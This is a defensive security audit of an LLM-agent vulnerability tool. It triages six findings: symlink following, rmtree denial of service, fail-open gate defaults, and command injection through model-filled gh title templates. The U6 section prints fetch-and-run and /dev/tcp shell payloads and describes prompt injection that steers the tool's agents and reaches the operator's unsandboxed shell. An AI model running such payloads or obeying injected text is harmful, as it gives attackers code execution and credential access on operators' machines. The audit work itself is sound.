# Cross-class re-dispatch: UNRESOLVED-CROSS-CLASS U1-U6

Scope: production source under `/Users/schenksj/tmp/x/vulnhunter`. `eval_rep/` and every `*_VULNHUNT_RESULTS_*` directory were excluded. This was a read-only trace; no project code was executed.

| # | Verdict | Class / CWE | Severity | Action for Phase 2b |
|---|---|---|---|---|
| U1 | CANDIDATE | CWE-59 (+ CWE-400) | Low | New sink; fold into the CAND-023 cluster as a separate fix site |
| U2 | SAFE (CWE-94) | — | — | Close. Side note: a forgeable post-session audit `repo_slug` is an amplifier of CAND-008 |
| U3 | SAFE | — | — | Close. The prior premise was wrong, but Gate 3 eliminates (CAND-052 / CAND-062) |
| U4 | CANDIDATE | CWE-755 / CWE-400 | Low | New finding (3 call sites) |
| U5 | CANDIDATE | CWE-636 (not CWE-306) | Low | Confirms CAND-108; the aggregate-result form triggers it deterministically |
| U6 | CANDIDATE | CWE-78 via CWE-1427 | High | New finding |

---

## U1: verify `stage_report` copytree follows symlinks from the reports repo. CANDIDATE (Low)

- **Input**: #35 / #38 (K13), the contents of the published reports repo (`publish.destination_repo`) selected by the issue's `vulnhunt-results-dir` marker.
- **Sink**: `vulnhunter-agent/agent/verify_resolve.py:251`, `shutil.copytree(downloaded.path, target)`. `symlinks` defaults to False, so the copy dereferences.
- **Class**: CWE-59 (link following), plus CWE-400 when a directory symlink points at a large tree (`/`, `$HOME`).
- **Data flow**: `verify.py:323` `stage_report(...)` → `verify_resolve.py:237` `download_named_report` → `issues_remote_report.py:218-236` `git clone --no-checkout` plus sparse checkout plus `git checkout`. Git materializes committed symlinks because `core.symlinks` defaults to true. `issues_remote_report.py:243-246` rglob matches the named directory → `verify_resolve.py:251` copytree follows every symlink inside it → the target files and directories are copied as regular files into `<scratch>/<run_id>/report/<name>/`. That scratch tree persists after the run (`verify.py:1194` prints it), and the verify agent reads it as the report (`cwd=run_dir`, verify_runner.py:275).
- **Gate 0**: Not intended. The function is meant to stage published report files, not host files.
- **Gate 1**: Reachable. `stage_report` has one production caller, `verify.py:323`, on the `--mode=verify` path.
- **Gate 2a**: Controlled by anyone with write access to the reports repo (same prerequisite as CAND-023). The results-dir name comes from the issue marker, which may be attacker-authored (VULN-005/006 accepted risk). No symlinks reach the repo from the publish path, because `publish.py:343` copytree also dereferences. The attacker therefore needs direct write access to the reports repo.
- **Gate 2b**: No `symlinks=True`, `is_symlink` check, or containment check exists in `stage_report` (verify_resolve.py:236-255) or `download_named_report` (issues_remote_report.py:169-260).
- **Gate 3**: Partially subsumed.
  - The disclosure outcome (host-file content reaching the LLM or the posted verdict) still needs the verify agent to repeat the content. A reports-repo writer can already get that through prompt injection, because the verify agent has unscoped, auto-approved `Read` (verify_runner.py:75-77, 270-272; CAND-043/049/008). The disclosure part is therefore not new.
  - Two outcomes are deterministic and remain:
    - (a) Host files are copied into the persistent verify scratch directory with no LLM step.
    - (b) Disk exhaustion or a verify crash from a symlink to a large or looping directory.
  - A dangling symlink makes copytree raise `shutil.Error`. `verify.py:322-334` catches only `ResolveError`, so the error escapes as an unhandled exception.
- **Severity**: Low. It needs reports-repo write access, and the disclosure part is subsumed.
- **Root cause**: copytree dereferences symlinks from an untrusted git checkout. **Fix** (separate from CAND-023's sites): `copytree(..., symlinks=True)` plus a post-copy rejection of links, or reject any `is_symlink()` entry before copying.

## U2: git in the clone after an agent-written `.git/config`. SAFE (CWE-94); amplifier note

- **Premise check**: `runner.py:570` `_git_context` (→ `_run_git`, runner.py:375) runs **before** the session (session at runner.py:703), so SG1-INJ's "git clone" premise holds for that call. There are two **post-session** calls, and the aggregator's framing holds for them:
  - `__main__.py:936` → `_short_sha` → `__main__.py:413` `git rev-parse --short HEAD`
  - `__main__.py:1187` → `_repo_slug_for_audit` → `__main__.py:1202` `_git_context(results_dir.parent)`, which runs `rev-parse --abbrev-ref HEAD`, `rev-parse --short HEAD`, `rev-parse HEAD` and `remote get-url origin` (runner.py:280, 289-290, 297)

  The agent's unscoped `Write` (CAND-008) can rewrite `<clone>/.git/config`.
- **Why SAFE for exec**: The argv is static and the executable is an absolute path resolved at import (runner.py:78, __main__.py:394). `rev-parse` and `remote get-url` do not refresh the index, so `core.fsmonitor` is not invoked, and they run no hooks. `core.pager` does not apply because output is captured (no tty). `core.sshCommand` and `credential.helper` do not apply because there is no transport. `include.path` and `url.*.insteadOf` only change values that are read. No config key makes these subcommands spawn a program. Gate 3 also applies: the same attacker, with the same `Write` capability, already gets code execution by writing `~/.claude/settings.json` hooks (CAND-008(b)).
- **Side effect (amplifier, not a new candidate)**: A post-session `remote.origin.url` rewrite controls `repo_slug` (runner.py:296-300 → `_normalize_repo_url`, `_repo_slug_from_url` runner.py:325-351, no allow-list). That value is written into the findings-stream and issue-transition audit records (`__main__.py:1167-1188`), which is audit misattribution (CWE-345). `_short_sha` output is hex-bounded, so it falls back to `"unknown"` on bad input. Fold this into CAND-008 as an audit-integrity sub-effect; Gate 3 does not make it a separate finding, because the same Write already yields host code execution.

## U3: benchmark judge `claude -p` with the default tool set. SAFE (Gate 3)

- **Premise check**: SG5-INJ's claim that "the judge passes no tools" is **wrong**. `harness/local_harness/benchmark/judge.py:92-97` runs `claude -p <prompt> --output-format text --model --system-prompt` with no `--tools`/`--allowedTools`/`--disallowedTools`, no `--setting-sources` and no `cwd` (it inherits the harness process cwd). The prompt embeds the untrusted README (judge.py:49-54, 72-86; run.py:284).
- **Why SAFE**:
  1. No attacker-visible output channel. The judge's only outputs are the stdout JSON parsed at judge.py:131-146 and the stored `reasoning`/`detected` fields (benchmark/run.py:286-298 → local `state` file). Non-interactive `-p` mode auto-denies tools that need approval (Bash, Write, WebFetch), and the codebase grants no allow rules. Whatever a steered `Read` returns lands only in the operator's local state file.
  2. Gate 3: the same attacker (the author of the scanned benchmark repo) already has deterministic host code execution in the same benchmark run. `scan.py:207-223` runs `claude -p` with `cwd=<attacker clone>` (project settings and hooks load), `--allowedTools ... Bash`, and `--permission-mode acceptEdits` (CAND-052). That path strictly dominates a judge-side Read.
  3. Verdict forgery through the judge is already CAND-062 (plus CAND-067 for planted results).

  Record the corrected premise in the SG5-INJ disposition.

## U4: harness `clean_prior_results` / `clean_incomplete_results` call `rmtree` on a symlink. CANDIDATE (Low)

- **Input**: #52 (K29), directory entries in the attacker-controlled benchmark or batch target clone.
- **Sinks**:
  - `harness/local_harness/scan.py:108` `shutil.rmtree(full_path)` (in `clean_prior_results`). `os.path.isdir` at scan.py:107 is True for a symlink to a directory. `rmtree` then raises `OSError("Cannot call rmtree on a symbolic link")` on all Python 3 versions (local interpreter 3.9.6).
  - `harness/local_harness/scan.py:88`, the same pattern in `clean_incomplete_results`.
- **Callers (Gate 1, exhaustive)**:
  1. `benchmark/run.py:179`, in the loop at 177-180 inside `phase_scan`, with no try. `main()` at run.py:436-437 has no try either, so the whole benchmark aborts before any target is scanned. **Uncaught.**
  2. `batch/run.py:134`, under `--resume`, with no try. The batch run aborts. **Uncaught.**
  3. `scan.py:300`, on the retry path inside the future. It is caught at scan.py:350, so only that target fails.

  SG5-LOG's SAFE rested on the catch at scan.py:350, which covers only caller 3.
- **Gate 0**: Not intended. The cleanup is meant to delete stale results.
- **Gate 2a**: The target repo author controls it. They commit a symlink such as `x_VULNHUNT_RESULTS_y -> /tmp` (any existing directory without a README.md over 100 bytes, so `has_valid_results`, scan.py:64-70, does not skip it). `git clone` materializes the symlink.
- **Gate 2b**: None. There is no `os.path.islink` check and no `try` or `onerror` handler.
- **Gate 3**: The outcome is a deterministic, persistent abort of the entire multi-target benchmark or batch run. It repeats on every rerun until someone removes the link by hand, and it fires before any scan runs. In the benchmark path this is dominated by CAND-052 (the same attacker gets code execution in the scan phase of the same run), but that requires the scan to start. On `batch --resume` the abort also comes first. The fix is independent of CAND-052 (check `islink` and unlink the link instead of calling `rmtree`), so this is kept as a separate Low finding. Phase 2b may lower it to Informational if CAND-052 is treated as dominating.
- **Severity**: Low (DoS of an operator tool; untrusted-repo author).

## U5: `run-gates.py` defaults of `FULL`/`VERIFIED` when keys are absent. CANDIDATE (Low); confirms CAND-108

- **Sink**: `vulnhunter-fix/scripts/run-gates.py:60-61`. `tier = result.get("completeness_tier") or "FULL"` and `status = result.get("status") or "VERIFIED"`. These values feed `check-body-completeness.py:111-114`: `## Residual Risk` is required only when `tier != FULL`, and `## Breaking Change` only when `status == BREAKING_CHANGE`.
- **Absent-input analysis**: `references/result-schema.json` is a top-level `oneOf`: `{branches:[findingResult...]}` OR `findingResult`. `status` and `completeness_tier` are required only inside `findingResult`. An aggregate `{branches:[...]}` result is schema-valid and never has the top-level keys. For every aggregate result, run-gates therefore enforces neither section, even when a branch is `BREAKING_CHANGE` or `MITIGATION`/`WORKAROUND`. The flat form is also unprotected at run time, because run-gates never calls `validate-result.py`; that happens only at the prompt level (verify.md:552).
- **Gate 3**: A malicious writer of `result.json` could write `"VERIFIED"`/`"FULL"` explicitly. The finding is the deterministic fail-open for legitimate aggregate (multi-finding cluster) results: a partial or breaking fix ships in a PR body without the mandated residual-risk and breaking-change disclosure. CVB-style fail-open, so exempt from Gate 3.
- **Class**: CWE-636 (Not Failing Securely). The aggregator's CWE-306 is a misfit because no authentication is involved.
- **Severity**: Low. It is an integrity gap in the PR-body disclosure gate, with no direct attacker capability. **Fix**: fail closed when either key is absent, and for `branches` derive the worst-case tier and any `BREAKING_CHANGE` across branches.

## U6: LLM-substituted double-quoted `gh` arguments in vulnhunter-fix delivery. CANDIDATE (High)

- **Input**: #60 / #61, finding titles and cluster names. The attacker controls them through any `vulnhunter`-labeled issue or a steered `Full report:` (CAND-075/076), or through a scan README steered by the scanned repo.
- **Sinks** (bash templates the model fills in and runs through the Claude Code Bash tool):
  - `vulnhunter-fix/prompts/deliver.md:381` `--title "fix(security): <cluster name> — <N> findings"`
  - `deliver.md:120` `--title "Security Finding: VULN-NNN — Short Title"`
  - `deliver.md:151`, `:159` `--title "fix(security): VULN-NNN — Short Title"`
  - `deliver.md:191` (model-authored title)

  Inside double quotes, `$(...)` and backticks are expanded by the shell.
- **Class**: CWE-78 (OS command injection) reached via CWE-1427 (LLM-templated shell).
- **Data flow**: issue or report title → `scripts/parse_results.py:57-67` (`title` = regex group `(.+?)`, which allows everything except `|`) or `issue_intake.py:137` (`title: str`) → `findings.json` (`references/finding-schema.json:14`: `{"type":"string","minLength":1}`, no character restriction) → `clusters.json` name, which the model derives from member titles (`cluster_score.py:104-140` only rejects generic names) → the model substitutes the name into `deliver.md:381` / `:120` / `:151` → the `bash` double-quoted argument expands `` `…` `` / `$(…)`.
- **Gate 0**: Not intended. The title is meant to be a literal string.
- **Gate 1**: Reachable. Phase 5 Deliver runs in both fork and in-place modes (deliver.md:118-160, 377-384).
- **Gate 2a**: Attacker-controlled (see the input above; CAND-075/076 show that issue authorship is not bound).
- **Gate 2b**: None in the codebase. There is no quoting or escaping guidance: a grep for shlex, `%q`, "command substitution" and "title escape" across SKILL.md, prompts and references returns nothing relevant. There is no `--title` file variant (only `--body-file` is used), and the title schema is unrestricted. Whether substitution happens depends on the model, but the templates invite a verbatim paste.
- **Gate 3 (new capability)**: CAND-075 already lets attacker-authored findings steer fix workers that write and run exploit tests inside Claude Code's Bash sandbox. U6 adds a path **outside** that sandbox. `vulnhunter-fix/SKILL.md:162-196` requires that when any `gh`/`git` call fails in the sandbox (TLS, keychain, transport errors, which are common and documented as intermittent), the model prints "exactly ONE command … exactly as you would have run it" for the **operator to paste into their own terminal**. The attacker's `$(…)` then runs in the operator's unsandboxed shell, with their `gh` credentials, SSH keys and keychain. That is new relative to the sandboxed test execution in CAND-075. It is also a different fix: pass titles through a file or a single-quoted, escaped variable, and restrict the title character set at parse time.
- **Severity**: High. Nominally High+ (arbitrary command execution on the operator's workstation from an unauthenticated issue author), lowered one tier because it depends on the model transcribing the text verbatim and on a sandbox `gh` failure for the unsandboxed variant.
- **Exploitability**: Payloads must avoid `|` to survive the parse_results.py table regex, for example `` `curl -so/tmp/x https://h/x;sh /tmp/x` `` or `$(sh</dev/tcp/…)`. Titles from issues have no such restriction. Phase 2b should run an empirical LLM transcription test.
